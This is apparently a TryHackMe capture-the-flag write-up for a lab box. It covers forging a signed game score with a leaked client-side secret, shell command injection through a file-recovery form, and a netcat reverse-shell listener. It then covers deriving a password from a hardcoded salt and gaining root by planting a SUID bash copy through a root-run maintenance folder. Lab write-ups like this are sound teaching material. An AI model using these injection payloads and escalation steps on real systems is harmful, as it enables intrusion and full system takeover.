# TryHackMe — SQ1: The Unwinnable Game (AOC 2026 Sidequest)

This room is part of TryHackMe's Advent of Cyber 2026 sidequests.

---

## Recon

Standard full-port sweep first:

```
nmap -Pn -sS -sV -sC -A -T4 -p- 10.49.173.46

PORT      STATE SERVICE VERSION
22/tcp    open  ssh     OpenSSH 9.6p1 Ubuntu 3ubuntu13.5
31337/tcp open  http    Werkzeug httpd 3.1.9 (Python 3.12.3)
|_http-title: Cypher Creek Ransom Portal
```

Werkzeug dev server on a high port — Flask app, almost certainly the whole challenge. `dirsearch` came back empty (small custom app, no junk endpoints), so the attack surface is just what's rendered on the page.

## The "unwinnable" game

The portal is a whack-a-mole style minigame — click the Yeti before he vanishes, submit your score, beat an impossible threshold to "win" and unlock `/vault`. The flavor text makes the point explicit: nobody has ever won it in five years. That's the tell — the win condition isn't meant to be beaten by playing, it's meant to be forged.

Pulled the page source for the game logic (`/static/game.js`) and found the whole scoring scheme sitting in plaintext:

```js
const SCORE_SECRET = "yeti-loves-round-numbers";
...
async function submitScore(finalScore) {
  const sig = hmacSha256Hex(SCORE_SECRET, String(finalScore));
  const res = await fetch("/api/score", {
    method: "POST",
    headers: { "Content-Type": "application/json" },
    body: JSON.stringify({ score: finalScore, sig }),
  });
  ...
}
```

Client computes an HMAC-SHA256 over the score using a secret that's shipped to the browser. Classic "never trust the client" setup — if the secret and the signing scheme are visible, I can forge any score I want without touching the game at all.

## Forging the win

Didn't even bother going to a separate script for this one — the signing logic needed CryptoJS for the HMAC, so I just pulled that in on the fly from the browser dev console and fired the forged request straight from the page itself:

```js
// Load CryptoJS
const script = document.createElement("script");
script.src = "https://cdnjs.cloudflare.com/ajax/libs/crypto-js/4.2.0/crypto-js.min.js";

script.onload = async () => {
    const secret = "yeti-loves-round-numbers";
    const score = 1000;

    const sig = CryptoJS.HmacSHA256(
        String(score),
        secret
    ).toString(CryptoJS.enc.Hex);

    console.log("Signature:", sig);

    const response = await fetch("/api/score", {
        method: "POST",
        headers: {
            "Content-Type": "application/json"
        },
        body: JSON.stringify({ score, sig })
    });

    const data = await response.json();
    console.log("Response:", data);

    if (data.won) {
        window.location.href = "/vault";
    }
};

document.head.appendChild(script);
```

Pasted it into the console on the game page and let it run:

```
> Signature: a4e1f3c6... (HMAC-SHA256 of "1000" with the leaked secret)
> Response: {message: "That's... not supposed to happen.", ok: true, won: true}
```

`won: true` triggered the redirect straight to `/vault`.

`/vault` dropped the first flag right in the page body:

```
THM{REDACTED}
```

## Vault: command injection in "file recovery"

The vault page has a second feature past the flag — a "File recovery" form that takes a household name and asks the relay to pull files for it out of the "Cypher Stream". Smells like it's shelling out to a backend script with the input dropped in unsanitized.

Tested with a basic chained command:

```
Input:  creekside_in && id
Output:
[recover] searching the Cypher Stream for 'creekside_in'...
[recover] no bundle for 'creekside_in' in the stream.
[recover] check the household name and try again.
uid=1001(relay) gid=1001(relay) groups=1001(relay)
```

Confirmed — unsanitized shell command injection, executing as the `relay` user. Chained a few more commands to get oriented and grab the loot:

```
Input:  creekside_in && ls -al /home/relay
...
drwxrwxr-x 4 relay relay 4096 Nov  5 12:07 relay-app
-rw-r----- 1 relay relay   35 Nov  5 12:07 user.txt
```

```
Input:  creekside_in && cat /home/relay/user.txt
...
THM{REDACTED}
```

```
Input:  creekside_in && cat /home/relay/relay-app/*
...
app.py
static
templates
```

Second flag secured through pure injection, no shell needed yet — but a reverse shell makes the rest of the box much less painful than one-liners through a text box.

## Reverse shell as relay

Set up a listener and injected a bash reverse shell through the same recovery field:

```
nc -nvlp 4445
listening on [any] 4445 ...
connect to [192.168.145.166] from (UNKNOWN) [10.49.173.46] 34012
relay@tryhackme-2404:~/relay-app$ ls
app.py
static
templates
```

## Privesc: relay → operator

Checked `.bash_history` — half the privesc chain was sitting right there:

```
relay@tryhackme-2404:~$ cat .bash_history
whoami
cd /opt
cd cypher-stream
python3 keygen.py
cat flag_enum.txt
cat keygen.py
python3 keygen.py
su operator
exit
```

Followed the trail into `/opt/cypher-stream`:

```
relay@tryhackme-2404:/opt/cypher-stream$ cat flag_enum.txt
THM{REDACTED}
```

And the actual bug — a "key rotation" utility that isn't random at all:

```python
# keygen.py
"""
Cypher Stream relay. Operator key rotation utility.
Regenerates the operator maintenance account's password whenever the
relay is re-imaged, so we never ship the same password twice across
deployments. Derives from the box's own hostname plus our fixed
rotation salt. Deterministic, no state to lose, no secret to leak in
a config file.

Do not commit the salt anywhere public. (B.)
"""
ROTATION_SALT = "ransommit-cypher-2026"

def operator_password() -> str:
    hostname = socket.gethostname()
    digest = hashlib.sha256((hostname + ROTATION_SALT).encode()).hexdigest()
    return digest[:16]
```

The password is just `sha256(hostname + hardcoded_salt)[:16]`. The script is world-readable and the salt is baked in — "deterministic" here just means "guessable by anyone who can read this file." Grabbed the hostname and reproduced it myself instead of trusting the script's own output:

```
relay@tryhackme-2404:/opt/cypher-stream$ hostname
tryhackme-2404

relay@tryhackme-2404:/opt/cypher-stream$ python3 -c 'import hashlib; print(hashlib.sha256(("tryhackme-2404"+"ransommit-cypher-2026").encode()).hexdigest()[:16])'
88986b5ea2e6d9c5
```

Matched the keygen's own output exactly, confirming it. Switched user:

```
relay@tryhackme-2404:/opt/cypher-stream$ su operator
Password: 88986b5ea2e6d9c5
operator@tryhackme-2404:~$ whoami
operator
```

```
operator@tryhackme-2404:~$ cat operator.txt
THM{REDACTED}
```

## Privesc: operator → root

`operator` has no sudo rights, but the README in the home directory spells out the escalation path for free:

```
operator@tryhackme-2404:~$ cat README
Operator,

You don't get sudo. You know why. Whatever needs doing that requires
root, a restart, a cleanup, a config reload, drop it in maintenance/
and it gets picked up and actioned within a few seconds.

Don't make me regret this.

(Y.)
```

`ps aux` confirms a root-owned watcher process is actually running against that exact directory:

```
root   609  0.0  0.2  19832 11648 ?  Ss  15:17  0:00 /usr/bin/python3 /opt/cypher-stream/relay-maintenance-runner.py
```

Couldn't read the runner's source (`Permission denied`), but I don't need to — I just need something root will execute. Dropped a script into the watched `maintenance/` folder to grab a SUID copy of bash:

```
operator@tryhackme-2404:~/maintenance$ cat > ~/maintenance/root.sh <<'EOF'
#!/bin/bash
cp /bin/bash /tmp/rootbash
chmod 4755 /tmp/rootbash
EOF
```

A few seconds later:

```
operator@tryhackme-2404:~/maintenance$ ls -al /tmp
-rwsr-xr-x  1 root root 1446024 Dec  4 15:50 rootbash
```

Runner picked it up, executed it as root, and left a setuid root shell behind.

```
operator@tryhackme-2404:~/maintenance$ cd /tmp
operator@tryhackme-2404:/tmp$ ./rootbash -p
rootbash-5.2# whoami
root
```

```
rootbash-5.2# cat /root/root.txt
THM{REDACTED}
```

Root.

## Recap

| Stage | Flaw | Flag |
|---|---|---|
| Score forging | HMAC secret shipped client-side in `game.js` | `THM{REDACTED}` |
| Vault recovery form | Unsanitized shell command injection | `THM{REDACTED}` |
| relay → operator | Password derived from a guessable, hardcoded-salt keygen script | `THM{REDACTED}` / `THM{REDACTED}` |
| operator → root | Root-run "maintenance" watcher executes anything dropped in a writable folder | `THM{REDACTED}` |

Every stage of this box is the same lesson wearing a different hat: don't put trust on the side of the line you don't control — not the client's score, not a "secret" baked into a readable script, not a folder a root process will blindly execute from.
